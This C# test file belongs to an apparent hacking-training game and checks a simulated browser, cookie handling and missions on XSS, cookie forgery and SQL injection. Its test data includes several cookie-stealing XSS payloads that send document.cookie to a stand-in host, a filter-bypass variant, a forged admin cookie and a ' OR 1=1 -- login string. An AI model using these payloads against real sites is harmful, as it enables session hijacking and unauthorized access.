using Hackdot.Core.Services;
using Hackdot.Core.Services.Missions;
using Hackdot.Core.Services.Web;

namespace Hackdot.Core.Tests;

public class CookieAndScriptTests
{
    private const string Log = "/var/log/nginx/access.log";

    private static readonly MissionCatalog Catalog = MissionCatalog.LoadEmbedded();

    private static (WebBrowser Browser, Models.VirtualFileSystem Player) Open(string mission, string address)
    {
        var player = Catalog.CreateFileSystem(Catalog.Find(mission)!);
        var browser = new WebBrowser(player);
        browser.Open(address);
        return (browser, player);
    }

    private static string Script(string html, string cookie = "a=1; b=2") =>
        string.Join('|', PageScripts.Run(html, cookie, "http://site.example/page").Select(happened => $"{happened.Kind}:{happened.Text}"));

    [Theory]
    [InlineData("<script>alert(1)</script>", "Alert:1")]
    [InlineData("<SCRIPT >alert('hi' + ' ' + \"you\");</SCRIPT>", "Alert:hi you")]
    [InlineData("<script>fetch('http://192.0.2.5/?c=' + document.cookie)</script>", "Request:http://192.0.2.5/?c=a=1; b=2")]
    [InlineData("<script>fetch(`http://192.0.2.5/?c=${document.cookie}`)</script>", "Request:http://192.0.2.5/?c=a=1; b=2")]
    [InlineData("<script>fetch('/x', { method: 'POST', body: document.cookie }).then(r => r.text())</script>", "Request:/x")]
    [InlineData("<script>new Image().src = '/x?' + btoa(document.cookie)</script>", "Request:/x?YT0xOyBiPTI=")]
    [InlineData("<script>var i = new Image(); i.src = '/x?' + encodeURIComponent('a b')</script>", "Request:/x?a%20b")]
    [InlineData("<script>document.location='http://192.0.2.5/?'+document.cookie</script>", "Request:http://192.0.2.5/?a=1; b=2")]
    [InlineData("<script>window.location.href = '/x'</script>", "Request:/x")]
    [InlineData("<script>document.write('<img src=\"/x?' + document.cookie + '\">')</script>", "Request:/x?a=1; b=2")]
    [InlineData("<script>let u = '/x'\nlet c = document.cookie // comment\nfetch(u + c)</script>", "Request:/xa=1; b=2")]
    [InlineData("<img src=x onerror=alert(1)>", "Alert:1")]
    [InlineData("<img src=x onerror=\"fetch('/x?c=' + document.cookie)\">", "Request:/x?c=a=1; b=2")]
    [InlineData("<img src='x' onerror='fetch(&quot;/x&quot;)'/>", "Request:/x")]
    [InlineData("<svg onload=alert(document.domain)>", "Alert:site.example")]
    [InlineData("<details open ontoggle=alert(1)>", "Alert:1")]
    [InlineData("<input autofocus onfocus=alert(1)>", "Alert:1")]
    [InlineData("<img src=\"http://192.0.2.5/pixel.png\">", "Request:http://192.0.2.5/pixel.png")]
    [InlineData("<script>console.log('a', 2)</script>", "Log:a 2")]
    [InlineData("<b onclick=alert(1)>hi</b> <img onerror=alert(1)> <!-- <script>alert(1)</script> -->", "")]
    [InlineData("&lt;script&gt;alert(1)&lt;/script&gt;", "")]
    [InlineData("<script>alert(x)</script>", "Error:ReferenceError: x is not defined")]
    [InlineData("<script>alert('x</script>", "Error:SyntaxError: Invalid or unexpected token")]
    [InlineData("<script>alert(1</script>", "Error:SyntaxError: missing ) after argument list")]
    [InlineData("<script>steal()</script><script>alert(2)</script>", "Error:ReferenceError: steal is not defined|Alert:2")]
    public void Scripts_AreActedOut(string html, string expected) => Assert.Equal(expected, Script(html));

    [Fact]
    public void Scripts_NeverHangOrCrashOnStrangeText()
    {
        Script("<script>" + new string('(', 5000) + "</script>");
        Script("<script>document.write('<script>document.write(1)</scr' + 'ipt>')</script>");

        const string alphabet = "<>'\"`(){}[]/=+;.,$\\ax1 \n";
        var random = new Random(1);

        for (var i = 0; i < 5000; i++)
        {
            var typed = string.Concat(Enumerable.Range(0, random.Next(1, 30)).Select(_ => alphabet[random.Next(alphabet.Length)]));
            Script($"<script>{typed}</script>");
            Script($"<img src=x onerror={typed}>");
        }
    }

    [Fact]
    public void Cookies_ComeFromTheSite_AndCanBeChanged()
    {
        var (browser, _) = Open("coffee-and-cookies", "http://192.0.2.82/");
        var cookie = Assert.Single(browser.Cookies);
        Assert.Equal("role=guest", System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(cookie.Value)));

        // The same machine by name has the same cookies.
        browser.Open("http://coffee/service/");
        Assert.Equal(403, browser.Page!.Response!.Status);
        Assert.Equal(cookie, Assert.Single(browser.Cookies));

        Assert.False(browser.SetCookie("two words", "x"));
        Assert.False(browser.SetCookie("x", "a;b"));
        Assert.True(browser.SetCookie("other", "1"));
        browser.RemoveCookie("other");
        Assert.Single(browser.Cookies);
    }

    [Theory]
    [InlineData("cm9sZT1hZG1pbg==", 200)]
    [InlineData("cm9sZT1hZG1pbgo=", 200)]   // echo without -n
    [InlineData("role=admin", 403)]
    [InlineData("", 403)]
    public void CoffeeAndCookies_OpensForTheRightCookie(string value, int status)
    {
        var (browser, _) = Open("coffee-and-cookies", "http://192.0.2.82/");
        browser.SetCookie("visitor", value);
        browser.Open("http://192.0.2.82/service/");

        Assert.Equal(status, browser.Page!.Response!.Status);
        Assert.Equal(status == 200, browser.Page.Source.Contains(Catalog.Find("coffee-and-cookies")!.Flag));
    }

    [Fact]
    public void ALogin_IsACookieToo()
    {
        var (browser, _) = Open("any-password-will-do", "http://192.0.2.80/");
        Assert.Empty(browser.Cookies);

        browser.Submit("/login", "post", new Dictionary<string, string> { ["username"] = "' OR 1=1 --", ["password"] = "x" });
        Assert.Equal("session", Assert.Single(browser.Cookies).Key);

        browser.RemoveCookie("session");
        browser.Reload();
        Assert.Equal("http://192.0.2.80/", browser.Page!.Address);
    }

    [Theory]
    [InlineData("<script>fetch('http://192.0.2.5/?c=' + document.cookie)</script>")]
    [InlineData("<script>fetch(‘http://192.0.2.5/?c=’ + document.cookie)</script>")]   // a phone's quotes
    [InlineData("<script>new Image().src='http://dottech-sec/'+document.cookie</script>")]
    [InlineData("<svg onload=\"location='//192.0.2.5?'+document.cookie\">")]
    public void TheGuestBook_SendsTheRobotsCookieToThePlayersLog(string greeting)
    {
        var mission = Catalog.Find("the-guest-book")!;
        var (browser, player) = Open(mission.Id, "http://192.0.2.83/");
        browser.Submit("/guestbook", "post", new Dictionary<string, string> { ["name"] = "Pat", ["message"] = greeting });

        var lines = player.GetFile(Log)!.Content.Split('\n');
        Assert.Contains(lines, line => line.StartsWith("192.0.2.83 ") && line.Contains(mission.Flag));
        Assert.DoesNotContain(lines, line => line.StartsWith("192.0.2.5 ") && line.Contains(mission.Flag));
        Assert.Equal("http://192.0.2.83/guestbook", browser.Page!.Address);
        Assert.Contains(browser.Events, happened => happened.Kind == ScriptEventKind.Request);

        // Nothing of the script reaches the page that is drawn.
        Assert.DoesNotContain("document.cookie", System.Text.Json.JsonSerializer.Serialize(browser.Page.Html!.Body.OfType<object>()));
    }

    [Fact]
    public void TheGuestBook_DoesNothingForOrdinaryGreetings()
    {
        var mission = Catalog.Find("the-guest-book")!;
        var (browser, player) = Open(mission.Id, "http://192.0.2.83/");
        var before = player.GetFile(Log)!.Content;
        browser.Submit("/guestbook", "post", new Dictionary<string, string> { ["name"] = "Pat", ["message"] = "Happy <b>birthday</b>!" });

        Assert.Equal(before, player.GetFile(Log)!.Content);
        Assert.Empty(browser.Events);
        Assert.Contains("Happy <b>birthday</b>!", browser.Page!.Source);
        Assert.DoesNotContain(mission.Flag, browser.Page.Source);
    }

    [Theory]
    [InlineData("<script>fetch('http://192.0.2.5/?c=' + document.cookie)</script>", false)]
    [InlineData("<img src=x onerror=\"fetch('http://192.0.2.5/?c=' + document.cookie)\">", true)]
    [InlineData("<SCRIPT>fetch('http://192.0.2.5/?c=' + document.cookie)</SCRIPT>", true)]
    [InlineData("<scr<script>ipt>fetch('http://192.0.2.5/?c=' + document.cookie)</scr</script>ipt>", true)]
    public void BorrowedSession_NeedsAWayPastTheFilter(string message, bool works)
    {
        var mission = Catalog.Find("borrowed-session")!;
        var (browser, player) = Open(mission.Id, "http://192.0.2.84/ask");
        browser.Submit("/ask", "post", new Dictionary<string, string> { ["message"] = message });

        var stolen = player.GetFile(Log)!.Content.Split('\n').FirstOrDefault(line => line.StartsWith("192.0.2.84 "));
        Assert.Equal(works, stolen is not null);

        browser.Open("http://192.0.2.84/admin/");
        Assert.Equal(403, browser.Page!.Response!.Status);

        if (stolen is not null)
        {
            browser.SetCookie("session", stolen.Split("session=")[1].Split(' ')[0]);
            browser.Reload();
            Assert.Contains(mission.Flag, browser.Page!.Source);
        }
    }

    [Fact]
    public void Curl_ShowsCookies_AndIsWrittenInTheLog()
    {
        var coffee = new Services.Terminal.CommandInterpreter(new ShellSession(Catalog.CreateFileSystem(Catalog.Find("coffee-and-cookies")!)), TestTerminal.Text);
        Assert.Contains("Set-Cookie: visitor=cm9sZT1ndWVzdA==", coffee.Run("curl -i http://192.0.2.82/"));

        var guestBook = new Services.Terminal.CommandInterpreter(new ShellSession(Catalog.CreateFileSystem(Catalog.Find("the-guest-book")!)), TestTerminal.Text);
        guestBook.Run("curl \"http://192.0.2.5/?c=test\"");
        Assert.Contains("GET /?c=test HTTP/1.1\" 200", guestBook.Run("cat " + Log));
    }
}
